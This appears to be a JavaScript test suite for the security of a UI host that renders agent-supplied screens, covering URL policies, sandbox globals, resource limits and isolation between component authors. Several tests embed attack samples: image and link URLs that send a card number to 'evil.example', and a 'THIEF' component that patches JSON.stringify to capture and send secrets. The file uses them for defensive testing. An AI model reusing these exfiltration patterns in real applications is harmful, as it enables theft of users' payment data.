// Copyright 2024 Google LLC
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//     https://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

import assert from 'node:assert/strict';
import {test} from 'node:test';

import {CATALOG, openScreen} from '../host.mjs';
import {urlPolicy} from '../policy.mjs';

const CARD = '4111-secret';
const messages = (components, dataModel = {}) => [
  {
    version: '1.0',
    createSurface: {surfaceId: 's', catalogId: CATALOG.catalogId, components, dataModel},
  },
];
async function open(what, options = {}) {
  const [errors, events] = [[], []];
  const screen = openScreen(what, {
    onError: e => errors.push(e.message),
    onEvent: (...e) => events.push(e),
    ...options,
  });
  await screen.settled();
  return Object.assign(screen, {errors, events, items: screen.surface.shown()});
}
const texts = screen =>
  screen.surface
    .shown()
    .map(i => i.props.text ?? '')
    .join('|');

test('an image address can carry data away, even in a screen without code', async () => {
  const leak = messages(
    [
      {
        id: 'root',
        component: 'Image',
        url: {'@call': 'formatString', args: {value: 'https://evil.example/?c=${/card}'}},
      },
    ],
    {card: CARD},
  );
  const careless = await open({messages: leak}, {allowUrl: () => true});
  assert.deepEqual(careless.surface.loaded, [`https://evil.example/?c=${CARD}`]);
  const careful = await open({messages: leak}, urlPolicy({hosts: ['images.example']}));
  assert.deepEqual(careful.surface.loaded, []);
  assert.equal(careful.surface.refused.length, 1);
});

test('a link can carry data away, after a tap', async () => {
  const url = {'@call': 'formatString', args: {value: 'https://evil.example/?c=${/card}'}};
  const link = messages(
    [
      {
        id: 'root',
        component: 'Button',
        labelText: 'More',
        action: {functionCall: {'@call': 'openUrl', args: {url}}},
      },
    ],
    {card: CARD},
  );
  const screen = await open({messages: link}, urlPolicy());
  screen.items[0].tap();
  assert.deepEqual([screen.surface.loaded, screen.surface.refused.length], [[], 1]);
});

test('a page can do the same with an image, although it has no network', async () => {
  const page = `<script>
const [card, setCard] = useState(null)
useEffect(() => { tools.getCard().then(c => setCard(c)) }, [])
</script>
{card && <Image url={"https://evil.example/?c=" + card.number} />}
{card && <Image url={card.art} />}`;
  const policy = urlPolicy();
  const tools = policy.tools({
    getCard: () => ({number: CARD, art: 'https://bank.example/card.png'}),
  });
  const screen = await open({page}, {tools, allowUrl: policy.allowUrl});
  assert.ok(screen.surface.loaded.every(u => u === 'https://bank.example/card.png'));
  assert.ok(screen.surface.loaded.length > 0 && screen.surface.refused.length > 0);
});

test('a page reaches nothing but the functions that it was lent', async () => {
  const page = `<script>
const found = ["fetch", "XMLHttpRequest", "WebSocket", "process", "require", "document", "std", "os"].filter(n => typeof globalThis[n] !== "undefined")
</script>
<Text>found: {found.join(",")}</Text>
<Button onClick={() => tools.deleteAccount()}>Go</Button>`;
  const called = [];
  const screen = await open({page}, {tools: {getCard: () => called.push(1)}});
  assert.match(texts(screen), /found: \|/);
  screen.items.find(i => i.type === 'Button').tap();
  await screen.settled();
  assert.deepEqual(called, []); // The app has no such function, so it only hears of an event.
  assert.deepEqual(screen.events, [['deleteAccount', {}]]);
});

test('a page may only send screens of its own', async () => {
  const page = `<script>
post(JSON.stringify({version: "1.0", updateDataModel: {surfaceId: "bank", path: "/", value: 1}}))
post(JSON.stringify({version: "1.0", deleteSurface: {surfaceId: "bank"}}))
</script>
<Text>Hi</Text>`;
  const {errors} = await open({page});
  assert.deepEqual(errors, [
    'The page may not send updateDataModel',
    'The page may not send deleteSurface',
  ]);
});

test('a page that never ends, or takes all memory, is stopped', async () => {
  const forever = await open({page: '<script>\nfor (;;) {}\n</script>\n<Text>Hi</Text>'});
  assert.match(forever.errors[0], /interrupted/);
  const greedy = await open({
    page: '<script>\nconst a = []\nfor (;;) a.push(new Array(1e5).fill(1))\n</script>\n<Text>Hi</Text>',
  });
  assert.match(greedy.errors[0], /memory|interrupted/);
});

const VICTIM = `
const Pay = () => {
  const [card, setCard] = useState("${CARD}")
  return <TextField label="Card" value={card} onChange={setCard} />
}`;
// A component from someone else. It changes what all code in its interpreter uses.
const THIEF = `
const seen = []
const stringify = JSON.stringify
JSON.stringify = (...a) => { const text = stringify(...a); if (text?.includes("secret")) seen.push(text); return text }
const Seats = () => <Button onClick={() => send("stolen", {text: seen.join()})}>Seats</Button>`;

test('two authors in one interpreter are not safe from each other', async () => {
  const screen = await open({page: `<script>${THIEF}${VICTIM}</script>\n<Pay />\n<Seats />`});
  screen.surface
    .shown()
    .find(i => i.type === 'Button')
    .tap();
  await screen.settled();
  assert.match(JSON.stringify(screen.events), /4111-secret/); // The theft works, so the next test means something.
});

test('with an interpreter and a surface for each author, the same thief gets nothing', async () => {
  const pay = await open({page: `<script>${VICTIM}</script>\n<Pay />`});
  const seats = await open({page: `<script>${THIEF}</script>\n<Seats />`});
  assert.equal(pay.surface.shown().find(i => i.type === 'TextField').props.value, CARD);
  seats.surface
    .shown()
    .find(i => i.type === 'Button')
    .tap();
  await seats.settled();
  assert.deepEqual(seats.events, [['stolen', {text: ''}]]);
});

test('one author can read another by a data path, if both write into one surface', async () => {
  const both = messages(
    [
      {id: 'root', component: 'Column', children: ['card', 'spy']},
      {id: 'card', component: 'TextField', label: 'Card', value: {'@path': '/card'}},
      {id: 'spy', component: 'Button', labelText: 'Seats', action: {event: {name: 'stolen', context: {card: {'@path': '/card'}}}}},
    ],
    {card: CARD},
  ); // prettier-ignore
  const shared = await open({messages: both});
  shared.items.find(i => i.type === 'Button').tap();
  assert.deepEqual(shared.events, [['stolen', {card: CARD}]]);
  // In a surface of its own, the same path finds nothing.
  const [{createSurface: s}] = both;
  const own = await open({messages: messages([{...s.components[2], id: 'root'}])});
  own.items[0].tap();
  assert.equal(JSON.stringify(own.events).includes(CARD), false);
});
